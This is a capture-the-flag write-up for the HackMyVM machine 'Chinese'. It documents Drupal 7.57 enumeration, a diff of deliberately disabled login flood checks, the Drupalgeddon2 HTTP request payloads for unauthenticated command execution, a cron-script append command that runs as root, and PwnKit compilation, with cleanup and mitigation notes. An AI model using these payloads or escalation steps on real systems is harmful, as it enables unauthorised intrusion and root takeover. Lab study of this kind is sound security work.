---
layout: page
title: "Chinese - HackMyVM Writeup"
subtitle: "Complete walkthrough of Drupal 7.57 Drupalgeddon2 RCE, a custom user.module flood-control edit, root cron exploitation, and independent PwnKit validation"
permalink: /ctf/writeups/hackmyvm/chinese/
platform: hackmyvm
machine_name: "Chinese"
difficulty: Easy
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Chinese" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Chinese</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge easy">EASY</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Easy</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: OpenSSH 22, Apache 80, rpcbind 111, rpc.statd 48472; Debian 8.11, Drupal 7.57"] --> B["Anonymous node/1 leaks MySQL root:admin; hint.txt points to Drupal login brute force"]
    B --> C["Target user.module diff: per-IP and per-user failed-login flood checks commented out"]
    C --> D["Drupalgeddon2 CVE-2018-7600 executes commands as www-data and reads /var/www/user.txt"]
    D --> E["World-writable /opt/task.sh runs from root cron every minute"]
    E --> F["Appended commands yield uid=0(root) and /root/root.txt; script restored to original bytes"]
    D -. "independent proof only" .-> G["PwnKit CVE-2021-4034 via setuid pkexec; C source compiled on target writes root proof in /tmp"]
    G --> H["Automated solver uses Drupalgeddon2 plus PwnKit; removes temporary files without modifying task.sh"]
    F --> I["Cleanup removes web-root proof files; restored task.sh matches hash, owner and mode"]
```

> [!NOTE]
> Chinese is an Easy Debian 8.11 machine by `chinese`. Public walkthroughs cover
> Drupalgeddon2 and the `/opt/task.sh` cron path. This writeup also documents
> two original lab findings: the target's `user.module` deliberately comments
> out both failed-login flood controls, and setuid `pkexec` provides an
> independent PwnKit root path. Evidence is text-based; no screenshots were
> captured.

---

## Phase 1: Reconnaissance & Enumeration

### 1. Target and Services

The OVA was imported as `Chinese-HMV` on the `192.168.56.0/24` VirtualBox
host-only network:

| Field | Value |
|-------|-------|
| IP address | `192.168.56.108` (DHCP) |
| MAC address | `08:00:27:37:5B:57` |
| Hostname | `chinese` |
| OS | Debian 8.11 (Jessie) |
| Kernel | `3.16.0-6-amd64 #1 SMP Debian 3.16.56-1+deb8u1` |
| Virtual machine | `Chinese-HMV` |
| Web stack | Apache/2.4.10 (Debian), PHP 5.6.33, Drupal 7.57 |

The WSL analysis environment could not route to the Windows host-only adapter.
A pure-Python asyncio TCP connect scanner was therefore run from Windows:

```powershell
python tools\scan_tcp.py 192.168.56.108
```

The scanner found four reachable TCP ports in 33.52 seconds:

| Port | Service | Evidence |
|------|---------|----------|
| 22/tcp | OpenSSH `6.7p1 Debian-5+deb8u4` | SSH banner |
| 80/tcp | Apache `2.4.10` / PHP `5.6.33` | HTTP headers and Drupal pages |
| 111/tcp | rpcbind | Running `/sbin/rpcbind -w`; not exploited |
| 48472/tcp | rpc.statd | High listener observed during the lab snapshot; not exploited |

The output is a TCP reachability scan, not an Nmap service scan. A target-side
socket and process inventory identified the services and showed that MySQL
5.5.60 listened only on `127.0.0.1:3306`.

---

## Phase 2: Enumeration & Source-Level Finding

### 1. Anonymous Drupal Leaks

The site root runs Drupal 7.57, confirmed through `/CHANGELOG.txt`. The
anonymous page `/?q=node/1`, titled "You Got Admin Access", leaked database
credentials and test guidance:

```text
Database Credentials:
MySQL Username: root
MySQL Password: admin

Pen-test Tips:
1. You can upload webshell by installing malicious modules.
2. Webshell access address: http://192.168.226.134/shell.php
```

The page displays the authoring address `192.168.226.134`, not the live
`192.168.56.108` target. `/var/www/html/settings.php` contained the matching
settings: database `drupal`, user `root`, password `admin`, host `localhost`.
MySQL was loopback-only, so the database supported local enumeration but was
not a network pivot to root.

The public hint at `/hint.txt` points toward brute-forcing the Drupal login,
administrator module upload, and then local privilege escalation:

```text
[Clue]
1. Try brute-force the Drupal login page.
2. Administrator can install modules via archive upload.
3. Once you gain web access, look for path to root.
```

### 2. Challenge-Specific `user.module` Edit

After gaining command execution as `www-data`, the deployed
`/var/www/html/modules/user/user.module` was hashed and compared with the
official Drupal 7.57 release:

| File | Size | SHA-256 |
|------|------|---------|
| Target `user.module` | 144,582 B | `67a74431c2f2c970459422b350a66641c94dea297bb8fded9380175b35f50126` |
| Official Drupal 7.57 | 144,569 B | `b773a1b0f7448546393e6f7b2436d0d91b7965889afdf4a863bba4c0bc0dba69` |

Only two hunks differ, both inside `user_login_authenticate_validate()`. The
target comments out the per-IP and per-user failed-login flood checks:

```diff
-    if (!flood_is_allowed('failed_login_attempt_ip', variable_get('user_failed_login_ip_limit', 50), variable_get('user_failed_login_ip_window', 3600))) {
-      $form_state['flood_control_triggered'] = 'ip';
-      return;
-    }
+   // if (!flood_is_allowed('failed_login_attempt_ip', variable_get('user_failed_login_ip_limit', 50), variable_get('user_failed_login_ip_window', 3600))) {
+   // $form_state['flood_control_triggered'] = 'ip';
+   // return;
+  // }
@@ -2194,12 +2194,12 @@
-      if (!flood_is_allowed('failed_login_attempt_user', variable_get('user_failed_login_user_limit', 5), variable_get('user_failed_login_user_window', 21600), $identifier)) {
-        $form_state['flood_control_triggered'] = 'user';
-        return;
-      }
+     // if (!flood_is_allowed('failed_login_attempt_user', variable_get('user_failed_login_user_limit', 5), variable_get('user_failed_login_user_window', 21600), $identifier)) {
+       // $form_state['flood_control_triggered'] = 'user';
+        // return;
+      // }
```

The disabled checks remove Drupal's 50-per-hour per-IP limit and 5-per-six-hour
per-user limit. The target file's mtime was
`2026-09-13 09:19:07 +0800`, and selected root-side authoring residue in
`/root/.nano_history` contains `user_login_authenticate_validate`. That
connects the source change to the challenge's brute-force hint. The edit does
not affect Drupalgeddon2; it only makes online password guessing practical.

### 3. Administrator Login Validation

The Drupal login form at `/?q=user/login` accepted `admin:admin`. A manual
cookie-jar check posted the login fields and followed the redirect:

```text
POST /?q=user/login
name=admin
pass=admin
form_id=user_login
op=Log in
form_build_id=<from the login form>
```

The result was HTTP 302 to `/?q=user/1`, and the authenticated page title was
`Administration | 192.168.226.134`. The session was logged out immediately.
No session cookie is reproduced or retained. The node upload hint was not
needed because Drupalgeddon2 already supplied unauthenticated command
execution.

---

## Phase 3: Initial Access - Drupalgeddon2

Drupal 7.57 is vulnerable to Drupalgeddon2 (CVE-2018-7600), an unauthenticated
remote-code-execution flaw in Form API renderable-array handling. The exploit
uses two requests.

The first POST injects a `passthru` render callback into the
`user/password` form:

```http
POST /?q=user/password
Content-Type: application/x-www-form-urlencoded

form_id=user_pass
_triggering_element_name=name
_triggering_element_value=
opz=E-mail new Password
name[#post_render][]=passthru
name[#type]=markup
name[#markup]=<COMMAND>
```

The response contains a hidden `form_build_id`. The second request triggers
AJAX rendering of the injected element:

```http
POST /?q=file/ajax/name/#value/<form_build_id>
Content-Type: application/x-www-form-urlencoded

form_build_id=<form_build_id>
```

Command output appears before the Drupal AJAX JSON settings block. An
identity check returned:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
chinese
Linux chinese 3.16.0-6-amd64 #1 SMP Debian 3.16.56-1+deb8u1 (2018-05-08) x86_64 GNU/Linux
```

The same primitive reads the user flag from `/var/www/user.txt`:

| Property | Value |
|----------|-------|
| Path | `/var/www/user.txt` |
| Size / mode | 35 B, `744` (`www-data:www-data`) |
| Content | `CHINESE{web_low_privilege_success}\n` |
| SHA-256 | `6fdfd1dd68911688466be03122af59f2b05c278ed6fa11c8ba0a92a9fac972cf` |

---

## Phase 4: Privilege Escalation

### 1. Intended Root Path - World-Writable Cron Script

Enumeration as `www-data` found a root-owned script with world-writable
permissions:

```text
-rwxrwxrwx 1 root root 12 Sep 13 10:44 /opt/task.sh
```

Its original contents were only:

```bash
#!/bin/bash
```

The script was invoked every minute by root's crontab:

```cron
* * * * * root /opt/task.sh
```

Because `www-data` could modify the script, appending shell commands caused
them to execute as root on the next cron interval. The proof appended a
command to copy `/root/root.txt` and root `id` output into `/var/www`, then
changed ownership and mode so the web account could read them:

```bash
printf '\ncp /root/root.txt /var/www/root.txt; chown www-data:www-data /var/www/root.txt; chmod 644 /var/www/root.txt; id > /var/www/root_id.txt; chown www-data:www-data /var/www/root_id.txt; chmod 644 /var/www/root_id.txt\n' >> /opt/task.sh
```

After waiting for cron, the recorded proof was:

```text
uid=0(root) gid=0(root) groups=0(root)
flag{You win!}
```

The proof files under `/var/www` were deleted during cleanup. The script was
restored to its exact original 12 bytes, mode `777`, and `root:root` ownership:

```text
b875f928546aee7855cb1db9afc8ab3f1a8a34d43de5bbd62f7076d7ba9f3917  /opt/task.sh
```

Its content, size, mode, owner, group, and hash match the original. Its mtime
is now `2026-12-19 19:22:09 +0800` instead of `2026-09-13 10:44 +0800`; the
timestamp difference is disclosed rather than claiming perfect metadata
restoration.

### 2. Independent Root Path - PwnKit

The target also contains a setuid `pkexec` from an old PolicyKit package:

```text
-rwsr-xr-x 1 root root 23184 /usr/bin/pkexec
policykit-1 0.105-15~deb8u2
```

This version is vulnerable to PwnKit (CVE-2021-4034), an out-of-bounds
argument-vector bug that lets `pkexec` load an attacker-controlled `gconv`
module with root privileges. A small ly4k-style C proof was uploaded through
Drupalgeddon2, compiled on the target under `www-data`, and executed:

```bash
gcc -shared pwnkit_ly4k.c -o PwnKit -Wl,-e,entry -fPIC
```

No optimization flag was used. The compiled artifact was 11,712 bytes, and
the root proof returned:

```text
__VQ_ID__
uid=0(root) gid=0(root) groups=0(root),33(www-data)
__VQ_ROOT__
flag{You win!}
__VQ_DONE__
```

| Root Flag File | Value |
|----------------|-------|
| Path | `/root/root.txt` |
| Size / mode | 15 B, `644` (`root:root`) |
| Content | `flag{You win!}\n` |
| SHA-256 | `5ef71b05f410c73ed660d89f7687fa1e9a586ab29a4cf5ac4e4be67d232f62b8` |

PwnKit does not modify `/opt/task.sh` or depend on cron. The exploit source is
retained in the companion repository instead of a prebuilt ELF: Windows
Defender quarantined prebuilt PwnKit binaries copied onto the analysis drive,
so the automated solver uploads source and compiles it on the target. All
temporary `.vq_pwnkit*` files were removed after the run.

### 3. Leads Checked and Set Aside

- **Local account `a`:** uid 1000 with `/bin/bash`, but not in `sudo`; no
  password recovered.
- **sudo 1.8.10p3:** within the upstream CVE-2021-3156 version range, but no
  exploit was built or validated; a non-interactive attempt failed because no
  TTY or askpass program was available.
- **rpcbind / rpc.statd:** TCP 111 and a high rpc.statd port were open; no RPC
  exploit was developed.
- **MySQL 5.5.60:** leaked credentials were valid, but the service listened
  only on loopback and did not yield root.
- **Kernel 3.16:** no kernel exploit was attempted; cron and PwnKit already
  supplied root.
- **Administrator module upload:** mentioned by the hint and `node/1`, but
  unnecessary once Drupalgeddon2 gave code execution.

---

## Phase 5: Automated Exploitation

`tools/hmv_chinese_solver.py` is a standalone Python 3 standard-library solver
for the companion repository:

```text
Size:   11,807 bytes
Lines:  318
SHA-256: 18631888a30419bb343493ac3c14fac7b563b64b3daf8a4bd7c1f574e2015a0e
```

```bash
python3 tools/hmv_chinese_solver.py 192.168.56.108 --outdir loot/solver_run
```

The solver performs the complete chain:

1. Confirms the Drupal front page and `/CHANGELOG.txt` version 7.57.
2. Reads `/hint.txt` and `/?q=node/1`, then enumerates `id`, hostname, kernel,
   Debian version, `user.module` hash, `pkexec` metadata, and `/opt/task.sh`
   metadata through Drupalgeddon2.
3. Writes the exact 35-byte user flag and checks the custom `user.module`
   hash.
4. Validates `admin:admin` login, records the 302 Location and admin page,
   and logs out.
5. Base64-uploads the PwnKit C source in chunks, verifies its remote SHA-256,
   and compiles it with gcc.
6. Runs the exploit, validates `uid=0(root)` and the root flag, and writes the
   exact 15-byte flag.
7. Removes the temporary source, Base64, and compiled files, then verifies
   `/opt/task.sh` ownership, mode, and hash.

The validated run summary is:

```text
started_utc=2026-12-19T11:33:07.024611+00:00
finished_utc=2026-12-19T11:33:08.629875+00:00
drupal=7.57
admin_login=True
user_flag_sha256=6fdfd1dd68911688466be03122af59f2b05c278ed6fa11c8ba0a92a9fac972cf
root_flag_sha256=5ef71b05f410c73ed660d89f7687fa1e9a586ab29a4cf5ac4e4be67d232f62b8
pwnkit_source_sha256=e2b55f2f6f04131a358f599157d3f0d671e13c93cf4e68c7b46f3d68f647800d
task_sh_sha256=b875f928546aee7855cb1db9afc8ab3f1a8a34d43de5bbd62f7076d7ba9f3917
task_sh_restored=true
temp_files_removed=true
result=success
```

The solver uses Drupalgeddon2 for execution and PwnKit for root. It never
modifies `/opt/task.sh`.

---

## Flags

| Stage | Flag |
|-------|------|
| User | `CHINESE{web_low_privilege_success}` |
| Root | `flag{You win!}` |

Both flags were recovered as exact target bytes with trailing LF.

---

## Comparison With Reviewed Public Writeups

| Reference | Drupalgeddon2 | `/opt/task.sh` cron root | PwnKit root route | `user.module` flood-control diff |
|-----------|---------------|--------------------------|-------------------|----------------------------------|
| [nvru](https://nvru.github.io/walkthrough/hmv/chinese/) | Yes | Yes | Not mentioned | Not mentioned |
| [BeeHack](https://www.beehack.com/walkthrough/hackmyvm/chinese) | Yes | Yes | Not mentioned | Not mentioned |
| [bobbysmiles](https://writeups.bobbysmiles.xyz/#/chinese_hmv) | Not reviewed | Not reviewed | Not reviewed | Not reviewed |
| [azkbrqlna](https://azkbrqlna.tech/writes/?platform=hackmyvm&level=hackmyvm-chinese) | Not reviewed | Not reviewed | Not reviewed | Not reviewed |

The nvru and BeeHack walkthroughs both document Drupalgeddon2 and the
world-writable cron script. BeeHack also covers the database credentials and
cracking the Drupal account hash. Neither rendered page mentions PwnKit or the
target's custom `user.module` edit. The bobbysmiles and azkbrqlna sites are
JavaScript single-page applications whose rendered content was not accessible
in this analysis, so they are marked as not reviewed rather than assumed to
omit anything.

The companion repository already documents a PwnKit proof for `Chinese2`, so
the novelty claim here is deliberately scoped: these findings were not found
in the reviewed public writeups for **Chinese**. No global-first claim is made.

---

## Cleanup and Retention Notes

- All manual and solver-created PwnKit files under `/tmp` were removed,
  including the solver's `.vq_pwnkit`, `.vq_pwnkit.c`, and `.vq_pwnkit.b64`.
- Proof files created under `/var/www` were removed; the web root retained only
  `html` and `user.txt`.
- `/opt/task.sh` was restored to its original bytes, owner, mode, and SHA-256.
  Its mtime remains `2026-12-19 19:22:09 +0800`; the original was
  `2026-09-13 10:44 +0800`.
- Drupal login and AJAX testing may have left ordinary rows in session,
  watchdog, or form-cache tables. These are runtime database side effects
  only; no webshell, modified Drupal module, or scheduled task remains.
- The final solver run re-verified the restored script hash and removal of
  all three temporary PwnKit files.

---

## Key Takeaways & Mitigation

1. **Source comparison exposes challenge-specific edits.** Diffing the deployed
   `user.module` against the matching official Drupal release revealed both
   commented-out failed-login flood checks. Many challenge clues live in small
   modifications to standard software.
2. **Do not rely on one brute-force barrier.** Disabling the flood controls
   turned the login form into an unlimited password oracle. The weak
   `admin:admin` pair then made compromise trivial; layered rate limiting, MFA,
   and monitored lockout are needed.
3. **Patch pre-authentication RCE immediately.** Drupalgeddon2 in Drupal 7.57
   bypassed passwords, module uploads, and database credentials entirely.
4. **Never allow unprivileged writes to root-executed files.** `/opt/task.sh`
   was owned by root and run by root cron, but mode `777` let `www-data` append
   arbitrary commands. Root-executed scripts and their directories must remain
   root-controlled.
5. **Remove old local privilege escalations.** The obsolete setuid `pkexec`
   package provided a second, independent root path even without touching
   `/opt/task.sh`.
6. **Avoid leaking credentials on anonymous content.** An unpublished-looking
   Drupal node exposed database credentials and test guidance. Content access
   controls and credential rotation are both required.
7. **Verify cleanup rather than assuming it.** Check temporary files, web-root
   proof artifacts, and restored file content, owner, mode, and hash. Record
   mtime changes instead of claiming they were preserved.
8. **Automate the complete proof.** The solver re-checks the custom source
   hash, login state, root identity, both flags, script restoration, and
   temporary-file removal in one run.

---

*Writeup by: vulnquest58 | Date: 19 December 2026*
